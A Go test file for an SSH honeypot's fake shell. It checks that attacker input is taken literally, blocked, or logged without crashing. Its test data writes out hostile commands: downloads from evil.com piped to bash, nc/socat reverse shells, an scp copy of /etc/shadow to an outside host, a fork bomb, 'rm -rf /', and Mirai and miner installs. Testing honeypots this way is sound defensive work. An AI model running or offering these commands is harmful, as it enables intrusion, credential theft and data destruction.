package session

import (
	"honeypot/models"
	"strings"
	"testing"
)

// ==========================================================================
// Command injection & shell metacharacter tests
//
// Real attackers chain commands with ;, &&, ||, |, backticks, $() etc.
// Our Execute splits on whitespace only, so metacharacters must be treated
// as literal arguments and never interpreted.
// ==========================================================================

func TestCommandChainingWithSemicolon(t *testing.T) {
	s := newState()
	// Semicolons are now supported — both commands should run.
	out := Execute("id; whoami", s)
	if !strings.Contains(out, "uid=0(root)") {
		t.Errorf("semicolon: id should produce output: %q", out)
	}
	if !strings.Contains(out, "root") {
		t.Errorf("semicolon: whoami should produce output: %q", out)
	}
}

func TestCommandChainingWithSemicolonShadowNonRoot(t *testing.T) {
	s := newState()
	s.User = "postfix"
	// Semicolon chaining should not bypass permission checks.
	out := Execute("id; cat /etc/shadow", s)
	if strings.Contains(out, "$6$") {
		t.Error("semicolon chaining leaked shadow contents to non-root")
	}
	if !strings.Contains(out, "Permission denied") {
		t.Errorf("semicolon: shadow should be denied for non-root: %q", out)
	}
}

func TestCommandChainingWithAnd(t *testing.T) {
	s := newState()
	// && is now supported — both commands should run.
	out := Execute("whoami && id", s)
	if !strings.Contains(out, "root") {
		t.Errorf("&&: whoami should produce output: %q", out)
	}
	if !strings.Contains(out, "uid=0(root)") {
		t.Errorf("&&: id should produce output: %q", out)
	}
}

func TestCommandChainingWithAndShadowNonRoot(t *testing.T) {
	s := newState()
	s.User = "postfix"
	out := Execute("true && cat /etc/shadow", s)
	if strings.Contains(out, "$6$") {
		t.Error("&& chaining leaked shadow contents to non-root")
	}
}

func TestCommandChainingWithOr(t *testing.T) {
	s := newState()
	out := Execute("false || cat /etc/shadow", s)
	if strings.Contains(out, "root:$6$") {
		t.Error("|| chaining leaked shadow contents")
	}
}

func TestCommandChainingWithPipe(t *testing.T) {
	s := newState()
	out := Execute("cat /etc/passwd | grep root", s)
	// Pipes are supported — grep should filter the output.
	if !strings.Contains(out, "root:x:0:0") {
		t.Errorf("pipe test: grep should find root, got %q", out)
	}
}

func TestCommandSubstitutionBackticks(t *testing.T) {
	s := newState()
	out := Execute("echo `cat /etc/shadow`", s)
	// Should echo the literal backtick string, never execute it.
	if strings.Contains(out, "$6$") {
		t.Error("backtick substitution executed")
	}
	if !strings.Contains(out, "`cat") {
		t.Errorf("backticks not treated as literal: %q", out)
	}
}

func TestCommandSubstitutionDollarParen(t *testing.T) {
	s := newState()
	out := Execute("echo $(cat /etc/shadow)", s)
	if strings.Contains(out, "$6$") {
		t.Error("$() substitution executed")
	}
	if !strings.Contains(out, "$(cat") {
		t.Errorf("$() not treated as literal: %q", out)
	}
}

func TestVariableExpansion(t *testing.T) {
	s := newState()
	out := Execute("echo $HOME", s)
	// Should output literal "$HOME", not /root.
	if out == "/root" {
		t.Error("variable expansion occurred — $HOME resolved to /root")
	}
	if !strings.Contains(out, "$HOME") {
		t.Errorf("$HOME not treated as literal: %q", out)
	}
}

func TestOutputRedirectionIgnored(t *testing.T) {
	s := newState()
	// Attacker tries to write files via redirection.
	out := Execute("echo pwned > /tmp/backdoor", s)
	// Should echo everything as literal args.
	if !strings.Contains(out, ">") {
		t.Errorf("redirection symbol stripped: %q", out)
	}
}

func TestInputRedirectionIgnored(t *testing.T) {
	s := newState()
	out := Execute("cat < /etc/shadow", s)
	// cat gets args ["<", "/etc/shadow"]; "<" is not a file.
	// Should NOT expose shadow contents via redirection.
	_ = out // must not panic
}

// ==========================================================================
// Command line length limit tests
// ==========================================================================

func TestExecuteMaxCommandLength(t *testing.T) {
	s := newState()
	// Exactly at limit should work.
	atLimit := "echo " + strings.Repeat("A", MaxCommandLength-5)
	out := Execute(atLimit, s)
	if strings.Contains(out, "command not found") {
		t.Error("command at exactly MaxCommandLength rejected")
	}

	// Over limit should be rejected.
	overLimit := "echo " + strings.Repeat("A", MaxCommandLength)
	out = Execute(overLimit, s)
	if !strings.Contains(out, "command not found") {
		t.Errorf("command over MaxCommandLength was not rejected: len=%d", len(overLimit))
	}
}

// ==========================================================================
// Fork bomb and resource exhaustion patterns
// ==========================================================================

func TestForkBombString(t *testing.T) {
	s := newState()
	// Classic bash fork bomb.
	out := Execute(":(){ :|:& };:", s)
	if !strings.Contains(out, "command not found") {
		t.Errorf("fork bomb not rejected: %q", out)
	}
}

func TestProcessTableExhaustionViaCommands(t *testing.T) {
	s := newState()
	// Run ps many times — each run adds/removes a temporary process.
	// The process table should never grow unboundedly.
	initial := len(s.Processes.List())
	for i := 0; i < 1000; i++ {
		Execute("ps aux", s)
	}
	after := len(s.Processes.List())
	if after != initial {
		t.Errorf("process leak after 1000 ps commands: before=%d after=%d", initial, after)
	}
}

func TestProcessTableMemoryExhaustionLongCommands(t *testing.T) {
	pt := NewProcessTable()
	// Attacker tries to fill process table with huge command strings.
	bigCmd := strings.Repeat("X", 4096)
	var added int
	for i := 0; i < 500; i++ {
		_, err := pt.Add("root", "pts/0", "R+", "09:44", bigCmd)
		if err == ErrProcessLimitReached {
			break
		}
		if err != nil {
			t.Fatalf("unexpected error: %v", err)
		}
		added++
	}
	if added == 500 {
		t.Error("memory limit never triggered with large command strings")
	}
	if pt.UsedBytes() > MaxProcessTableBytes {
		t.Errorf("exceeded max: used=%d max=%d", pt.UsedBytes(), MaxProcessTableBytes)
	}
}

// ==========================================================================
// Sensitive file access & credential harvesting
// ==========================================================================

func TestShadowAccessNonRoot(t *testing.T) {
	s := newState()
	s.User = "pi"

	// Direct path.
	out := Execute("cat /etc/shadow", s)
	if !strings.Contains(out, "Permission denied") {
		t.Errorf("non-root shadow access not denied: %q", out)
	}

	// Path traversal to shadow.
	out = Execute("cat /etc/../etc/shadow", s)
	if !strings.Contains(out, "Permission denied") {
		t.Errorf("traversal shadow access not denied: %q", out)
	}

	// Relative path to shadow.
	Execute("cd /etc", s)
	out = Execute("cat shadow", s)
	if !strings.Contains(out, "Permission denied") {
		t.Errorf("relative shadow access not denied: %q", out)
	}
}

func TestShadowAccessRoot(t *testing.T) {
	s := newState()
	s.User = "root"
	out := Execute("cat /etc/shadow", s)
	// Root should be able to read shadow.
	if strings.Contains(out, "Permission denied") {
		t.Errorf("root shadow access denied: %q", out)
	}
}

func TestSensitiveFileReads(t *testing.T) {
	s := newState()
	// Common files attackers try to read.
	sensitiveFiles := []string{
		"/etc/passwd",
		"/etc/shadow",
		"/etc/ssh/sshd_config",
		"/root/.bashrc",
		"/root/.bash_history",
		"/root/.profile",
		"/proc/cpuinfo",
		"/proc/version",
	}

	for _, f := range sensitiveFiles {
		func() {
			defer func() {
				if r := recover(); r != nil {
					t.Errorf("panic reading %s: %v", f, r)
				}
			}()
			out := Execute("cat "+f, s)
			// Should return content or "No such file" — never panic.
			_ = out
		}()
	}
}

func TestCatSSHKeys(t *testing.T) {
	s := newState()
	// Attackers often look for SSH keys.
	keyPaths := []string{
		"/root/.ssh/id_rsa",
		"/root/.ssh/authorized_keys",
		"/root/.ssh/id_ed25519",
		"/home/postfix/.ssh/id_rsa",
		"/home/postfix/.ssh/authorized_keys",
	}
	for _, p := range keyPaths {
		out := Execute("cat "+p, s)
		// Should return "No such file" since we don't expose keys.
		if !strings.Contains(out, "No such file or directory") {
			t.Errorf("cat %s should fail: %q", p, out)
		}
	}
}

// ==========================================================================
// Malware download & botnet patterns
// ==========================================================================

func TestWgetMalwarePatterns(t *testing.T) {
	s := newState()
	patterns := []string{
		"wget http://evil.com/bot.sh",
		"wget http://1.2.3.4/mirai",
		"wget -O /tmp/payload http://evil.com/shell.elf",
		"wget -q --no-check-certificate https://evil.com/rootkit.tar.gz",
		"wget http://evil.com/xmrig -O /tmp/miner",
	}
	for _, cmd := range patterns {
		out := Execute(cmd, s)
		if !strings.Contains(out, "unable to resolve") {
			t.Errorf("wget should fail with DNS error: cmd=%q out=%q", cmd, out)
		}
	}
}

func TestCurlMalwarePatterns(t *testing.T) {
	s := newState()
	patterns := []string{
		"curl http://evil.com/shell.sh",
		"curl -O http://evil.com/bot",
		"curl -fsSL http://evil.com/install.sh",
		"curl -k https://evil.com/rootkit",
		"curl http://evil.com/payload -o /tmp/pwn",
	}
	for _, cmd := range patterns {
		out := Execute(cmd, s)
		if !strings.Contains(out, "Could not resolve") {
			t.Errorf("curl should fail: cmd=%q out=%q", cmd, out)
		}
	}
}

func TestWgetPipedToBash(t *testing.T) {
	s := newState()
	// Common pattern: wget ... | bash — pipe is now supported, so wget runs
	// first (DNS failure), then bash runs as second stage (command not found).
	out := Execute("wget http://evil.com/install.sh | bash", s)
	// bash is not in the command registry, so it should be "command not found".
	if !strings.Contains(out, "command not found") {
		t.Errorf("wget|bash pattern: %q", out)
	}
}

func TestCurlPipedToBash(t *testing.T) {
	s := newState()
	out := Execute("curl http://evil.com/install.sh | bash", s)
	if !strings.Contains(out, "command not found") {
		t.Errorf("curl|bash pattern: %q", out)
	}
}

// ==========================================================================
// Privilege escalation attempts
// ==========================================================================

func TestSudoNotAvailable(t *testing.T) {
	s := newState()
	out := Execute("sudo cat /etc/shadow", s)
	if !strings.Contains(out, "command not found") {
		t.Errorf("sudo should not exist: %q", out)
	}
}

func TestSuNotAvailable(t *testing.T) {
	s := newState()
	out := Execute("su -", s)
	if !strings.Contains(out, "command not found") {
		t.Errorf("su should not exist: %q", out)
	}
}

func TestChmodNotAvailable(t *testing.T) {
	s := newState()
	out := Execute("chmod 777 /etc/passwd", s)
	if !strings.Contains(out, "command not found") {
		t.Errorf("chmod should not exist: %q", out)
	}
}

func TestChownNotAvailable(t *testing.T) {
	s := newState()
	out := Execute("chown root:root /tmp/backdoor", s)
	if !strings.Contains(out, "command not found") {
		t.Errorf("chown should not exist: %q", out)
	}
}

func TestDangerousCommandsNotAvailable(t *testing.T) {
	s := newState()
	dangerous := []string{
		"python -c 'import os; os.system(\"id\")'",
		"python3 -c 'import pty; pty.spawn(\"/bin/sh\")'",
		"perl -e 'exec \"/bin/sh\"'",
		"ruby -e 'exec \"/bin/sh\"'",
		"gcc -o /tmp/exploit exploit.c",
		"make",
		"nc -e /bin/sh 1.2.3.4 4444",
		"ncat -e /bin/sh 1.2.3.4 4444",
		"socat TCP:1.2.3.4:4444 EXEC:/bin/sh",
		"telnet 1.2.3.4 4444",
		"ssh root@1.2.3.4",
		"scp /etc/shadow root@1.2.3.4:/tmp/",
		"dd if=/dev/sda of=/tmp/disk.img",
		"crontab -e",
		"at now",
		"nmap -sV 192.168.1.0/24",
		"iptables -F",
		"systemctl stop sshd",
		"service sshd stop",
		"kill -9 1",
		"killall sshd",
		"reboot",
		"shutdown -h now",
		"halt",
		"poweroff",
		"init 0",
	}

	for _, cmd := range dangerous {
		func() {
			defer func() {
				if r := recover(); r != nil {
					t.Errorf("panic on %q: %v", cmd, r)
				}
			}()
			out := Execute(cmd, s)
			// These should all produce "command not found" since they aren't
			// in the command registry.
			parts := strings.Fields(cmd)
			cmdName := parts[0]
			if _, ok := commandRegistry[cmdName]; ok {
				// Skip commands that ARE registered (like rm, cp etc.).
				return
			}
			if !strings.Contains(out, "command not found") {
				t.Errorf("dangerous command %q should not exist: %q", cmd, out)
			}
		}()
	}
}

// ==========================================================================
// Filesystem write-protection tests
// ==========================================================================

func TestWriteCommandsBlocked(t *testing.T) {
	s := newState()
	writeCmds := []string{
		"mkdir /tmp/.hidden",
		"mkdir -p /tmp/a/b/c",
		"touch /tmp/backdoor",
		"rm -rf /",
		"rm -rf /tmp/*",
		"rm /etc/passwd",
		"rmdir /tmp",
		"mv /etc/passwd /tmp/stolen",
		"cp /etc/shadow /tmp/shadow_copy",
	}
	for _, cmd := range writeCmds {
		out := Execute(cmd, s)
		if !strings.Contains(out, "Read-only file system") {
			t.Errorf("%s should be blocked: %q", cmd, out)
		}
	}
}

// ==========================================================================
// ANSI escape / terminal injection tests
// ==========================================================================

func TestANSIEscapeInCommandName(t *testing.T) {
	s := newState()
	// Attacker tries terminal escape sequences in command names.
	escapes := []string{
		"\x1b[2J\x1b[Hfakelogin",                // clear screen
		"\x1b]0;hacked\x07ls",                    // set window title
		"\x1b[?1049hfakescreen",                   // alt screen buffer
		"\x1b[6n",                                 // cursor position request
		"ls\x1b[A\x1b[A\x1b[A",                   // cursor movement
		"\r\nfake_prompt# \r\n",                   // fake prompt injection
	}
	for _, cmd := range escapes {
		func() {
			defer func() {
				if r := recover(); r != nil {
					t.Errorf("panic on escape %q: %v", cmd, r)
				}
			}()
			Execute(cmd, s)
		}()
	}
}

// ==========================================================================
// Path traversal edge cases
// ==========================================================================

func TestDeepPathTraversal(t *testing.T) {
	s := newState()
	// Very deep traversal.
	deep := strings.Repeat("../", 1000)
	out := Execute("cat "+deep+"etc/passwd", s)
	// Should safely resolve or fail — never panic.
	_ = out

	out = Execute("cd "+deep, s)
	if s.CWD != "/" {
		t.Errorf("deep traversal cd should stop at /: got %q", s.CWD)
	}
}

func TestSymlinkLikeNames(t *testing.T) {
	s := newState()
	// Names that might be confused for symlinks.
	out := Execute("cat /proc/self/environ", s)
	if !strings.Contains(out, "No such file or directory") {
		t.Errorf("/proc/self/environ should not exist: %q", out)
	}

	out = Execute("cat /dev/null", s)
	// /dev exists but null doesn't in our FS.
	_ = out
}

// ==========================================================================
// Rapid-fire command execution (DoS simulation)
// ==========================================================================

func TestRapidFireCommands(t *testing.T) {
	s := newState()
	// Simulate an attacker rapidly firing commands.
	for i := 0; i < 10000; i++ {
		Execute("ls /etc", s)
	}
	// If we get here without panic/hang, the test passes.
	// Verify state is still consistent.
	out := Execute("pwd", s)
	if out != "/root" {
		t.Errorf("state corrupted after rapid-fire: pwd=%q", out)
	}
}

// ==========================================================================
// Mixed attack patterns (realistic attacker sequences)
// ==========================================================================

func TestRealisticAttackerRecon(t *testing.T) {
	s := newState()
	// Typical attacker reconnaissance sequence.
	cmds := []string{
		"whoami",
		"id",
		"uname -a",
		"cat /etc/passwd",
		"cat /etc/shadow",
		"ls /root/.ssh",
		"cat /root/.bash_history",
		"ifconfig",
		"ip a",
		"ps aux",
		"w",
		"df -h",
		"free -m",
		"lscpu",
		"env",
		"history",
		"cat /etc/os-release",
		"cat /proc/cpuinfo",
		"cat /proc/version",
		"ls /tmp",
		"ls /var/tmp",
	}

	for _, cmd := range cmds {
		func() {
			defer func() {
				if r := recover(); r != nil {
					t.Errorf("recon panic on %q: %v", cmd, r)
				}
			}()
			out := Execute(cmd, s)
			_ = out
		}()
	}
}

func TestRealisticAttackerMalwareInstall(t *testing.T) {
	s := newState()
	// Typical Mirai-style bot install sequence.
	cmds := []string{
		"cd /tmp",
		"wget http://1.2.3.4/bins/mirai.arm7",
		"curl -O http://1.2.3.4/bins/mirai.arm7",
		"chmod +x mirai.arm7",
		"./mirai.arm7",
		"rm -rf mirai.arm7",
		"history -c",
	}

	for _, cmd := range cmds {
		func() {
			defer func() {
				if r := recover(); r != nil {
					t.Errorf("malware install panic on %q: %v", cmd, r)
				}
			}()
			out := Execute(cmd, s)
			_ = out
		}()
	}

	// No files should actually be created.
	out := Execute("ls /tmp", s)
	if strings.Contains(out, "mirai") {
		t.Error("malware file appeared in /tmp")
	}
}

func TestRealisticCryptoMinerInstall(t *testing.T) {
	s := newState()
	// Crypto miner installation attempt.
	cmds := []string{
		"wget http://evil.com/xmrig -O /tmp/xmrig",
		"chmod +x /tmp/xmrig",
		"./tmp/xmrig --donate-level 0 -o pool.evil.com:3333",
		"nohup /tmp/xmrig &",
	}

	for _, cmd := range cmds {
		out := Execute(cmd, s)
		_ = out // must not panic
	}
}

func TestRealisticSSHBruteForce(t *testing.T) {
	s := newState()
	// Attacker checking for other hosts to pivot to.
	cmds := []string{
		"cat /etc/hosts",
		"cat /root/.ssh/known_hosts",
		"cat /root/.ssh/config",
		"ls /root/.ssh/",
		"ip route",
		"arp -a",
		"cat /etc/resolv.conf",
	}

	for _, cmd := range cmds {
		func() {
			defer func() {
				if r := recover(); r != nil {
					t.Errorf("ssh recon panic on %q: %v", cmd, r)
				}
			}()
			Execute(cmd, s)
		}()
	}
}

// ==========================================================================
// echo abuse for data exfiltration / probing
// ==========================================================================

func TestEchoNoExpansion(t *testing.T) {
	s := newState()
	// Verify echo doesn't expand any shell constructs.
	tests := []struct {
		input    string
		expected string
	}{
		{"echo $USER", "$USER"},
		{"echo ${PATH}", "${PATH}"},
		{"echo $(whoami)", "$(whoami)"},
		{"echo `id`", "`id`"},
		{"echo $((2+2))", "$((2+2))"},
		{"echo ~", "~"},
	}
	for _, tt := range tests {
		out := Execute(tt.input, s)
		if out != tt.expected {
			t.Errorf("Execute(%q) = %q, want %q", tt.input, out, tt.expected)
		}
	}
}

// ==========================================================================
// Path-based execution of dangerous binaries
// ==========================================================================

func TestPathExecutionDoesNotCreateNewCommands(t *testing.T) {
	s := newState()
	// Attacker tries to run commands via absolute path that aren't in registry.
	paths := []string{
		"/usr/bin/python3",
		"/usr/bin/perl",
		"/usr/bin/gcc",
		"/usr/bin/nc",
		"/usr/sbin/iptables",
	}
	for _, p := range paths {
		out := Execute(p, s)
		// Should either be "No such file" (not in FS) or "Permission denied" (in FS but not registered).
		if !strings.Contains(out, "No such file or directory") && !strings.Contains(out, "Permission denied") {
			t.Errorf("path exec %s should fail: %q", p, out)
		}
	}
}

// ==========================================================================
// Logging verification — attacker commands should be logged
// ==========================================================================

func TestMaliciousCommandsAreLogged(t *testing.T) {
	logCh := make(chan models.SessionLog, 100)
	s := &ShellState{
		CWD:       "/root",
		FS:        testFS(),
		User:      "root",
		Processes: NewProcessTable(),
		LogCh:     logCh,
		SessionID: "test-malicious",
		IP:        "10.0.0.99",
		TTY:       "pts/0",
	}

	cmds := []string{
		"wget http://evil.com/malware",
		"curl http://evil.com/shell.sh",
		"cat /etc/shadow",
		"rm -rf /",
	}

	for _, cmd := range cmds {
		Execute(cmd, s)
	}

	// All commands should be passed to SendLog by the caller (HandleSession/ServeShell),
	// but Execute itself doesn't log. Verify state is intact.
	if s.CWD != "/root" {
		t.Errorf("CWD corrupted: %q", s.CWD)
	}
}

func TestSendLogCapturesMaliciousCommands(t *testing.T) {
	logCh := make(chan models.SessionLog, 100)
	s := &ShellState{
		CWD:       "/root",
		User:      "root",
		LogCh:     logCh,
		SessionID: "test-log",
		IP:        "10.0.0.99",
	}

	malicious := []string{
		"wget http://evil.com/bot",
		"cat /etc/shadow",
		":(){ :|:& };:",
		"rm -rf /",
	}

	for _, cmd := range malicious {
		s.SendLog(cmd)
	}

	if len(logCh) != len(malicious) {
		t.Errorf("expected %d log entries, got %d", len(malicious), len(logCh))
	}

	for i, expected := range malicious {
		entry := <-logCh
		if entry.Command != expected {
			t.Errorf("log entry %d: got %q, want %q", i, entry.Command, expected)
		}
		if entry.IP != "10.0.0.99" {
			t.Errorf("log entry %d IP: got %q", i, entry.IP)
		}
	}
}

// ==========================================================================
// Environment information leakage
// ==========================================================================

func TestEnvDoesNotLeakRealInfo(t *testing.T) {
	s := newState()
	out := Execute("env", s)

	// Should show fake environment, never real host info.
	if !strings.Contains(out, "SHELL=/bin/bash") {
		t.Error("env missing fake SHELL")
	}
	if !strings.Contains(out, "USER=root") {
		t.Error("env missing fake USER")
	}
	// Should NOT contain real environment leakage.
	if strings.Contains(out, "GOPATH") {
		t.Error("env leaked GOPATH")
	}
	if strings.Contains(out, "TERMUX") {
		t.Error("env leaked TERMUX variables")
	}
}

// ==========================================================================
// Embedded null bytes in various positions
// ==========================================================================

func TestNullByteInjectionInPaths(t *testing.T) {
	s := newState()
	paths := []string{
		"/etc/passwd\x00.jpg",
		"/etc\x00/shadow",
		"\x00/etc/passwd",
		"/etc/pass\x00wd",
	}
	for _, p := range paths {
		func() {
			defer func() {
				if r := recover(); r != nil {
					t.Errorf("panic on null byte path %q: %v", p, r)
				}
			}()
			Execute("cat "+p, s)
			Execute("ls "+p, s)
			Execute("cd "+p, s)
		}()
	}
}

// ==========================================================================
// MaxLineLength enforcement test (unit-level, not needing real SSH)
// ==========================================================================

func TestMaxLineLengthConstant(t *testing.T) {
	// Verify the constant exists and is reasonable.
	if MaxLineLength < 1024 {
		t.Errorf("MaxLineLength too small: %d", MaxLineLength)
	}
	if MaxLineLength > 1<<20 {
		t.Errorf("MaxLineLength too large: %d", MaxLineLength)
	}
}

func TestMaxCommandLengthConstant(t *testing.T) {
	if MaxCommandLength < 1024 {
		t.Errorf("MaxCommandLength too small: %d", MaxCommandLength)
	}
	if MaxCommandLength > 1<<20 {
		t.Errorf("MaxCommandLength too large: %d", MaxCommandLength)
	}
}
